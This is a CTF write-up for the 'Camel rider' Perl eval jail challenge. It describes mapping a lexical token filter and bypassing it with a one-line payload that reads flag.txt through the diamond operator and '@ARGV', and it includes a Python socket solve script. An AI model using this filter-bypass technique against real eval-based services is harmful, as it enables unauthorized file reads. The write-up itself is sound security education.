# Camel rider — Frank (500 pts)

**Flag:** `NHNC{Nf8fnibf7fhiqfwbqubZmoyt6191qv3ri}`

## Challenge

No Hack No CTF 2026, category "Frank", 500 points. Prompt:

> Jail
> Hint: flag.txt

No handout files — this is a **remote-only** challenge. Connection info is an
*instancer*, not a direct `nc` target:

- Instancer page: `http://chal3.teagod.tech:14514`
- `POST /create` (with the CTFd-scoped `token` + a captcha field) mints a
  fresh, **short-lived** jail instance and returns an access point of the
  form `nc chal3.teagod.tech <port>`, with an explicit expiry timestamp
  (minutes, not hours).
- Connecting to that port drops you into a prompt:
  `Welcome to Camel Rider! Type ur code >`

## Recon

Since there was no handout, recon happened entirely against the live service:

1. **Instancer flow.** `POST /create` on the instancer returns an HTTP
   redirect plus a `session` cookie; `GET /` with that cookie (once correctly
   parsed — an early bug truncated the cookie value at the letter `n`) shows
   the currently-allocated instance, i.e. the `host:port` to `nc` into and
   its expiry. Each fresh instance gets a **new port** and a **new backing
   process**.

2. **Fingerprinting the jail.** Sending `print 1+1` returned `2` — this is a
   raw Perl `eval`-style REPL (`perl -v` reported `5.036003`), not a
   restricted shell. Sending `print "hi"` (double-quoted) returned `Meow`
   instead of executing — so the harness applies some kind of **token/regex
   filter** on the submitted line before `eval`-ing it, and `Meow` is the
   filter's rejection message.

3. **Mapping the filter by probing.** Systematically trying banned-looking
   constructs showed the filter blocks (all return `Meow`):
   - literal `"` / `'` quote characters
   - `system(...)`
   - backticks `` `...` ``
   - `open(...)` in any form (`open F,...`, `open(F,...)`, `open my $f,...`,
     inside a `do{...}` block — all `Meow`)
   - `readline`, `say`

   But some constructs are **allowed syntactically yet functionally
   neutered**: `print qx(cat flag.txt)` and `print glob q(*)` both eval
   without a `Meow` but return an **empty** result — `qx`/backtick-style
   command substitution and `glob`'s shell-out are disabled/sandboxed
   independently of the text filter.

   Key discovery: **`q(...)`/`qq(...)`/`chr` are allowed** — Perl's
   alternative quote-like operators let you build string literals without
   ever typing a `"` or `'` character, which is exactly what the filter is
   keying on for quoting.

This narrowed the problem to: *find a way to read a file's contents without
the literal tokens `open`, `readline`, `system`, backticks, or a quote
character* — since every "obvious" file-read primitive was individually
banned or neutered.

## Vulnerability / key insight

The general lesson: **a token/regex-based code filter in front of a full
language `eval` is not a semantic sandbox — it only blocks the syntax forms
the author thought of.** Perl in particular has an unusually large number of
implicit/operator-level equivalents for "obvious" builtins, and those
equivalents don't share tokens with the thing they replace:

- `q(...)` / `qq(...)` are string-quoting **operators**, not the `"`/`'`
  characters, so a quote-character filter misses them entirely.
- The **diamond operator** `<>` (also spelled `<ARGV>`) is Perl's classic
  "read from the files named on the command line, or STDIN if none given"
  idiom used in one-liners like `perl -ne 'print if /foo/' file.txt`.
  Crucially, if the program **sets `@ARGV` at runtime** before evaluating
  `<>`, Perl will **implicitly `open()`** each name in `@ARGV` and read from
  it — all without the script ever calling `open` or `readline` itself.
  The interpreter does the "banned" work internally; the *token* `open`
  never appears in the user's input.

So the filter's blocklist (`open`, `readline`, `system`, backticks, quotes)
is complete for the *direct* ways to read a file, but the diamond operator's
implicit-ARGV-open behavior is a **built-in bypass that uses none of those
tokens**: `@ARGV=q(flag.txt);print <>` sets the file list using the
quote-less `q()` operator, then reads it via `<>`, which silently
`open()`s `flag.txt` under the hood and returns its contents to `print`.

This is a recognizable pattern for pyjail/langjail-style challenges in any
language with rich "sugar" operators (Perl, Ruby, Python's `pathlib`/`open()`
aliases, PHP's stream wrappers): **enumerate every operator-level path to
the same primitive, not just the named-function path**, before trusting a
denylist filter.

## Exploitation

Step by step, using raw TCP against the freshly-minted instance:

1. Hit the instancer, `POST /create`, follow the `session` cookie, `GET /`
   to read off the current `host:port` and expiry.
2. `nc chal3.teagod.tech <port>` (or a raw socket) — read the banner
   `Welcome to Camel Rider! Type ur code >`.
3. Probe the filter (see Recon) to confirm `open`/`readline`/`system`/
   backticks/quotes are all `Meow`'d, and that `q(...)` is allowed.
4. Send the payload:
   ```perl
   @ARGV=q(flag.txt);print <>
   ```
5. The jail responds with the flag text directly — no `Meow`, because no
   banned token appears in the line.

The curated, minimal solve script (`writeup/submission/solve/solve.py`):

```python
#!/usr/bin/env python3
import re, socket, sys, time

FLAG_RE = re.compile(r"NHNC\{[^}]+\}")
PAYLOAD = "@ARGV=q(flag.txt);print <>"

def recv_until_idle(sock, idle=0.5, total=5.0):
    sock.setblocking(False)
    chunks, end, idle_end = [], time.time() + total, time.time() + idle
    while time.time() < end and time.time() < idle_end:
        try:
            data = sock.recv(4096)
        except BlockingIOError:
            time.sleep(0.02); continue
        if not data:
            break
        chunks.append(data)
        idle_end = time.time() + idle
    sock.setblocking(True)
    return b"".join(chunks)

def main(argv):
    host, port = argv[1], int(argv[2])
    with socket.create_connection((host, port), timeout=8) as sock:
        recv_until_idle(sock, idle=0.4, total=3)          # drain banner
        sock.sendall(PAYLOAD.encode() + b"\n")
        data = recv_until_idle(sock, idle=0.7, total=5).decode("utf-8", "replace")
    match = FLAG_RE.search(data)
    print(match.group(0) if match else data)

if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
```

Run as `python3 solve.py chal3.teagod.tech <port>` against a freshly-created
instance.

### The decoy-flag trap (anti-automation gotcha)

**This is the sharpest lesson from this challenge.** The jail does not
consistently return the same `flag.txt` contents. Repeated reads across
different fresh instances returned strings that are *cosmetically
identical* in shape (`NHNC{` + the same length/charset skeleton +  `}`) but
**textually different**, e.g.:

- Accepted by CTFd: `NHNC{Nf8fnibf7fhiqfwbqubZmoyt6191qv3ri}`
- A later fresh-instance read: `NHNC{nf8fnibf2fhiqfwbqubYmoyt3191qv3rs}` (decoy)

Because every new instance is a fresh process (probably re-generating or
re-templating `flag.txt` per instance, or the flag file legitimately differs
per-instance by design), an automated "nonce-gated fresh-instance
reproduction" check will **always get a *different*, locally-plausible-looking
flag on each re-run** — it can prove the *technique* reproduces (the payload
always extracts *some* flag-shaped string), but it can **never prove which
one is real** by itself. The only ground truth is the platform's own
accept/reject verdict on a specific submission.

**Practical takeaway:** for challenges backed by per-instance-varying oracle
data (uniquely-flagged/instanced services), don't gate "solved" on a local
regex match or a repeatable local re-run — submit the actual candidate flag
to the platform and treat *only* the organiser's `correct` verdict as
ground truth (this workspace's `flag_submission: human-only` policy exists
for exactly this class of trap: self-verify the *mechanism*, but let the
operator confirm the specific *value* against CTFd).

## Flag + lesson

`NHNC{Nf8fnibf7fhiqfwbqubZmoyt6191qv3ri}`

It worked because the filter was purely lexical (banned literal tokens),
while Perl offers operator-level equivalents (`q()` for quoting, `<>`'s
implicit-`@ARGV`-open for file reads) that never surface those tokens. The
reusable lesson: when facing a token/regex-filtered `eval` jail, brainstorm
*every syntactic route* to the primitive you need (not just the named
builtin), and — separately — never trust a locally-reproduced "flag" as
final when the target visibly varies its output per instance; confirm
against the platform.
